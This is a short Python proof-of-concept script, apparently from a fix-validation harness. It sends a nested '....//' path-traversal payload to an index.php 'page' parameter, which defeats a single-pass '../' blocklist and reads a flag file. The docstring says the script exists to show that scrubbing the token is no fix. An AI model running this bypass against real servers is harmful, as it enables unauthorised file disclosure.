"""Variant (class: path traversal / local file include, CWE-22) - blocklist bypass.

Same sink and entry point, but the traversal is written with nested ``....//`` segments. A
single non-recursive ``str_replace('../', '')`` pass (the kind a plausible bad fix adds) rewrites
each ``....//`` into ``../`` and so re-creates a working traversal from a string that did not
contain ``../`` to begin with. This payload therefore still reaches the flag against that blocklist
fix, demonstrating that scrubbing the ``../`` token is not a fix; only constraining the include
target at the root cause is. (On the unfiltered upstream the literal ``....`` directories do not
exist, so this variant's role is to defeat the blocklist control, not to add an upstream path.)

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Each "....//" collapses to "../" after one str_replace('../', '') pass.
PAYLOAD = "....//....//....//....//....//....//root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
